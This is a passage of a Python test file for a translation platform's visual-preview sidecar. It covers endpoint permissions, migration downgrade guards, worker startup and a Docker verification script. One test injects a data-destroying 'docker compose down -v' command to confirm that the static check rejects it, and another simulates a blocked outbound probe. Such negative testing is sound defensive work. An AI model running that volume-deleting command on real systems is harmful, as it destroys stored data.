        assert client.get(f"/api/v1/documents/{doc_id}/visual-preview", headers=unassigned_hdr).status_code == 404
        assert client.post(f"/api/v1/documents/{doc_id}/visual-preview", headers=unassigned_hdr, json={"mode": "target"}).status_code == 404
        assert client.get(lr["pages"][0]["image_url"], headers=unassigned_hdr).status_code == 404
        assert client.get(f"/api/v1/artifacts/{pdf_art_id}/download", headers=unassigned_hdr).status_code == 404
        assert client.get(f"/api/v1/artifacts/{page1_art_id}/download", headers=unassigned_hdr).status_code == 404

        # Client Portal Actor -> 403 Forbidden
        assert client.get(f"/api/v1/documents/{doc_id}/visual-preview", headers=cli_hdr).status_code == 403
        assert client.post(f"/api/v1/documents/{doc_id}/visual-preview", headers=cli_hdr, json={"mode": "target"}).status_code == 403
        assert client.get(f"/api/v1/artifacts/{pdf_art_id}/download", headers=cli_hdr).status_code == 403

        # Staleness detection when segment #2 is edited (#13)
        seg2 = segs_resp.json()["items"][1]
        upd2 = client.put(
            f"/api/v1/segments/{seg2['id']}/target",
            headers=tr_hdr,
            json={
                "target_text": "فصل دوم: طرزالعمل بررسی گمرکی ولایتی",
                "status": "draft",
                "based_on_revision_no": seg2["current_revision_no"],
                "idempotency_key": "phase3-save-2",
            },
        )
        assert upd2.status_code == 200
        stale_check = client.get(f"/api/v1/documents/{doc_id}/visual-preview?mode=target", headers=tr_hdr)
        assert stale_check.status_code == 200
        assert stale_check.json()["latest_render"]["is_stale"] is True

        # Areas #5 & #14: Unsupported formats (JSON, Markdown, XML) reject Tier-2 cleanly while Tier-1 works 100%!
        for fname, content_bytes, fmt_code in [
            ("strings.json", json.dumps({"app.title": "National Portal"}).encode("utf-8"), "json"),
            ("readme.md", b"# Guide\n\nTranslate this markdown section.", "md"),
            ("catalog.xml", b'<?xml version="1.0"?><catalog><entry> Tax Office </entry></catalog>', "xml"),
        ]:
            up_u = client.post(
                f"/api/v1/projects/{project_id}/documents",
                headers=pm_hdr,
                files={"file": (fname, content_bytes, "application/octet-stream")},
            )
            assert up_u.status_code in (200, 201), up_u.text
            u_doc_id = up_u.json()["id"]

            # Tier-1 preview works without regression
            t1 = client.get(f"/api/v1/documents/{u_doc_id}/preview", headers=pm_hdr)
            assert t1.status_code == 200
            assert t1.json()["fidelity_tier"] == 1
            assert t1.json()["visual_preview_capability"]["support_status"] == "unsupported"
            assert len(t1.json()["blocks"]) >= 1

            # GET /visual-preview returns 200 with honest unsupported capability metadata
            vp_get = client.get(f"/api/v1/documents/{u_doc_id}/visual-preview", headers=pm_hdr)
            assert vp_get.status_code == 200
            assert vp_get.json()["capability"]["format"] == fmt_code
            assert vp_get.json()["capability"]["supported"] is False
            assert vp_get.json()["tier1_preserved"] is True

            # POST /visual-preview rejects cleanly with 422 VISUAL_PREVIEW_FORMAT_UNSUPPORTED
            vp_post = client.post(
                f"/api/v1/documents/{u_doc_id}/visual-preview",
                headers=pm_hdr,
                json={"mode": "target"},
            )
            assert vp_post.status_code == 422
            assert vp_post.json()["error_code"] == "VISUAL_PREVIEW_FORMAT_UNSUPPORTED"


def test_migration_0014_fail_closed_downgrade_guard_and_clean_reupgrade(tmp_path: Path) -> None:
    """Area #15: Verify migration 0014 refuses downgrade when preview records exist, and downgrades cleanly when empty."""
    db_path = tmp_path / "mig_0014.db"
    db_url = f"sqlite:///{db_path.as_posix()}"
    cfg = AlembicConfig(str(BACKEND_DIR / "alembic.ini"))
    cfg.set_main_option("script_location", str(BACKEND_DIR / "migrations"))
    cfg.set_main_option("sqlalchemy.url", db_url)

    command.upgrade(cfg, "head")
    engine = create_db_engine(db_url)
    with Session(engine) as db:
        org = Organisation(slug="mig-0014-org", name="Mig 0014 Org")
        db.add(org)
        db.flush()
        job = ProcessingJob(
            organisation_id=org.id,
            job_type="render_preview",
            state="failed_final",
            current_stage="visual_render_sidecar",
            idempotency_key="mig-0014-test-job",
        )
        db.add(job)
        db.commit()
        org_id = org.id
        job_id = job.id

    with pytest.raises(RuntimeError, match="Refusing to downgrade migration 0014_visual_rendering_sidecar"):
        command.downgrade(cfg, "0013_multiformat_document_pipeline")

    with Session(engine) as db:
        row = db.get(ProcessingJob, job_id)
        assert row is not None
        db.delete(row)
        db.commit()
    engine.dispose()

    command.downgrade(cfg, "0013_multiformat_document_pipeline")
    command.upgrade(cfg, "head")


def test_review_finding1_and_finding2_compose_service_names_and_non_destructive_cleanup(
    tmp_path: Path,
) -> None:
    """PR #32 Review Findings 1 & 2: Static + runtime verification of Compose service names and non-destructive volume cleanup."""
    import http.server
    import json
    import subprocess

    compose_path = REPO_ROOT / "docker-compose.sidecar.yml"
    script_path = REPO_ROOT / "scripts" / "verify_sidecar_docker.sh"
    assert compose_path.is_file()
    assert script_path.is_file()

    # 1. Built-in static check passes on repository files
    ok_proc = subprocess.run(
        ["bash", str(script_path), "--check-static"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )
    assert ok_proc.returncode == 0, ok_proc.stderr

    # 2. Negative check: invalid service name (`sidecar`) or destructive `down -v` is caught by static check
    orig_script = script_path.read_text(encoding="utf-8")
    bad_svc_script = tmp_path / "bad_service.sh"
    bad_svc_script.write_text(
        orig_script.replace('SIDECAR_SERVICE="tmu-render-sidecar"', 'SIDECAR_SERVICE="sidecar"'),
        encoding="utf-8",
    )
    bad_svc_res = subprocess.run(
        ["bash", str(bad_svc_script), "--check-static"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )
    assert bad_svc_res.returncode != 0
    assert "sidecar" in bad_svc_res.stderr

    bad_vol_script = tmp_path / "bad_vol.sh"
    bad_vol_script.write_text(
        orig_script.replace("down --remove-orphans", "down -v --remove-orphans"),
        encoding="utf-8",
    )
    bad_vol_res = subprocess.run(
        ["bash", str(bad_vol_script), "--check-static"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )
    assert bad_vol_res.returncode != 0
    assert "Destructive" in bad_vol_res.stderr

    # 3. Full end-to-end execution of `verify_sidecar_docker.sh` against an instrumented mock `docker` CLI
    class _HealthHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = json.dumps(
                {"status": "healthy", "app_name": "TMU CAT Platform", "version": "1.0.0"}
            ).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, fmt: str, *args: Any) -> None:
            return

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _HealthHandler)
    api_port = srv.server_address[1]
    srv_thread = threading.Thread(target=srv.serve_forever, daemon=True)
    srv_thread.start()

    docker_log = tmp_path / "docker_calls.jsonl"
    fake_bin = tmp_path / "bin"
    fake_bin.mkdir()
    fake_docker = fake_bin / "docker"
    fake_docker.write_text(
        f"""#!{sys.executable}
import json, os, pathlib, sys
log_path = pathlib.Path({str(docker_log)!r})
args = sys.argv[1:]
with log_path.open("a", encoding="utf-8") as fh:
    fh.write(json.dumps({{"args": args, "data_mount": os.environ.get("TMU_CAT_DATA_MOUNT", "")}}) + "\\n")

if "exec" in args:
    idx = args.index("exec")
    rest = args[idx + 1:]
    while rest and rest[0].startswith("-"):
        rest = rest[1:]
    service = rest[0] if rest else ""
    cmd = rest[1:]
    if service == "tmu-render-sidecar" and cmd == ["id", "-u"]:
        sys.stdout.write("10001\\n")
        sys.exit(0)
    if service == "tmu-render-sidecar" and "ro_write_probe" in " ".join(cmd):
        sys.exit(1)  # /app read-only as expected
    if service == "tmu-render-sidecar" and "example.com" in " ".join(cmd):
        sys.exit(1)  # Egress blocked as expected
    if service == "tmu-cat-api" and "tmu-render-sidecar:8090/health" in " ".join(cmd):
        sys.stdout.write("    Sidecar healthy: LibreOffice 7.4 fonts: ok\\n")
        sys.exit(0)
    if service == "tmu-cat-api" and "/var/data" in " ".join(cmd):
        sys.exit(0)
    sys.stderr.write(f"Unexpected docker exec: service={{service}} cmd={{cmd}}\\n")
    sys.exit(99)
sys.exit(0)
""",
        encoding="utf-8",
    )
    fake_docker.chmod(0o755)

    try:
        env = dict(os.environ)
        env["PATH"] = f"{fake_bin}:{env.get('PATH', '')}"
        env["TMU_CAT_API_HOST_PORT"] = str(api_port)
        env["SKIP_RENDER_E2E"] = "1"
        env["TMPDIR"] = str(tmp_path)
        run_res = subprocess.run(
            ["bash", str(script_path)],
            cwd=str(REPO_ROOT),
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )
        assert run_res.returncode == 0, f"STDOUT:\n{run_res.stdout}\nSTDERR:\n{run_res.stderr}"
    finally:
        srv.shutdown()
        srv.server_close()

    calls = [
        json.loads(line)
        for line in docker_log.read_text(encoding="utf-8").splitlines()
        if line.strip()
    ]
    assert len(calls) == 7  # up, exec uid, exec ro_probe, exec egress, exec sidecar health, exec scratch clean, down

    # Every call used an isolated disposable bind-mount directory (NOT `tmu_cat_local_data`)
    data_mounts = {c["data_mount"] for c in calls}
    assert len(data_mounts) == 1
    isolated_dir = next(iter(data_mounts))
    assert "tmu-cat-sidecar-verify." in isolated_dir
    assert "tmu_cat_local_data" not in isolated_dir
    # Disposable scratch directory was cleaned up after `down`
    assert not Path(isolated_dir).exists()

    # Cleanup `down` never passed `-v` or `--volumes`
    down_args = calls[-1]["args"]
    assert "down" in down_args
    assert "-v" not in down_args
    assert "--volumes" not in down_args


def test_review_finding3_worker_startup_configured_vs_unconfigured_zero_polling(
    tmp_path: Path,
    live_sidecar_server: tuple[str, str],
) -> None:
    """PR #32 Review Finding 3: Unconfigured sidecar starts 0 worker threads and performs 0 background DB polls."""
    from sqlalchemy import event

    # 1. Unconfigured sidecar (`render_sidecar_url=""`, `render_worker_enabled=True`)
    unconfigured_settings = Settings(
        database_url=f"sqlite:///{(tmp_path / 'unconfigured_worker.db').as_posix()}",
        storage_root=tmp_path / "unconfigured_store",
        render_sidecar_url="",
        render_worker_enabled=True,
        render_worker_poll_seconds=0.1,
    )
    app_unconfigured = create_app(unconfigured_settings)
    assert app_unconfigured.state.render_sidecar_client is not None
    assert app_unconfigured.state.render_sidecar_client.is_configured() is False

    bg_vp_queries: list[str] = []

    def _on_before_cursor_execute(
        conn: Any,
        cursor: Any,
        statement: str,
        parameters: Any,
        context: Any,
        executemany: bool,
    ) -> None:
        if "visual_preview_renders" in statement.lower():
            bg_vp_queries.append(statement)

    event.listen(
        app_unconfigured.state.db_manager.engine,
        "before_cursor_execute",
        _on_before_cursor_execute,
    )
    try:
        with TestClient(app_unconfigured) as client:
            worker = app_unconfigured.state.visual_preview_worker
            assert worker.is_running is False
            assert "tmu-visual-preview-worker" not in [t.name for t in threading.enumerate()]
            # Direct `.start()` also refuses to start when sidecar client is unconfigured
            assert worker.start() is False
            assert worker.is_running is False

            # Observe across >3 poll intervals: zero polls and zero background DB queries
            bg_vp_queries.clear()
            time.sleep(0.35)
            assert worker.poll_count == 0
            assert bg_vp_queries == []

            # Tier-1 preview remains 100% functional while Tier-2 POST returns honest 503
            pm_hdr = _login_headers(client, "pm@tmu.local")
            pr = client.post(
                "/api/v1/projects",
                headers=pm_hdr,
                json={"name": "Unconfigured Sidecar Project", "source_locale": "en-US", "target_locale": "fa-AF"},
            )
            assert pr.status_code in (200, 201), pr.text
            proj_id = pr.json()["id"]
            up = client.post(f"/api/v1/projects/{proj_id}/sample-docx", headers=pm_hdr)
            assert up.status_code in (200, 201), up.text
            doc_id = up.json()["id"]

            t1 = client.get(f"/api/v1/documents/{doc_id}/preview", headers=pm_hdr)
            assert t1.status_code == 200
            assert t1.json()["fidelity_tier"] == 1

            t2_state = client.get(f"/api/v1/documents/{doc_id}/visual-preview", headers=pm_hdr)
            assert t2_state.status_code == 200
            assert t2_state.json()["sidecar_configured"] is False

            t2_post = client.post(
                f"/api/v1/documents/{doc_id}/visual-preview",
                headers=pm_hdr,
                json={"mode": "target"},
            )
            assert t2_post.status_code == 503
            assert t2_post.json()["error_code"] == "VISUAL_PREVIEW_SIDECAR_UNAVAILABLE"
            assert worker.is_running is False
            assert worker.poll_count == 0
    finally:
        event.remove(
            app_unconfigured.state.db_manager.engine,
            "before_cursor_execute",
            _on_before_cursor_execute,
        )

    # 2. Configured sidecar (`render_sidecar_url` set + `render_worker_enabled=True`) -> starts cleanly
    sidecar_url, sidecar_token = live_sidecar_server
    configured_settings = Settings(
        database_url=f"sqlite:///{(tmp_path / 'configured_worker.db').as_posix()}",
        storage_root=tmp_path / "configured_store",
        render_sidecar_url=sidecar_url,
        render_sidecar_shared_token=sidecar_token,
        render_worker_enabled=True,
        render_worker_poll_seconds=0.1,
    )
    app_configured = create_app(configured_settings)
    assert app_configured.state.render_sidecar_client.is_configured() is True
    with TestClient(app_configured):
        worker_cfg = app_configured.state.visual_preview_worker
        assert worker_cfg.is_running is True
        assert "tmu-visual-preview-worker" in [t.name for t in threading.enumerate()]
        deadline = time.monotonic() + 2.0
        while worker_cfg.poll_count < 1 and time.monotonic() < deadline:
            time.sleep(0.05)
        assert worker_cfg.poll_count >= 1
    assert app_configured.state.visual_preview_worker.is_running is False

    # 3. Configured URL with `render_worker_enabled=False` -> does not start worker
    disabled_settings = Settings(
        database_url=f"sqlite:///{(tmp_path / 'disabled_worker.db').as_posix()}",
        storage_root=tmp_path / "disabled_store",
        render_sidecar_url=sidecar_url,
        render_sidecar_shared_token=sidecar_token,
        render_worker_enabled=False,
    )
    app_disabled = create_app(disabled_settings)
    with TestClient(app_disabled):
        assert app_disabled.state.visual_preview_worker.is_running is False
        assert app_disabled.state.visual_preview_worker.poll_count == 0

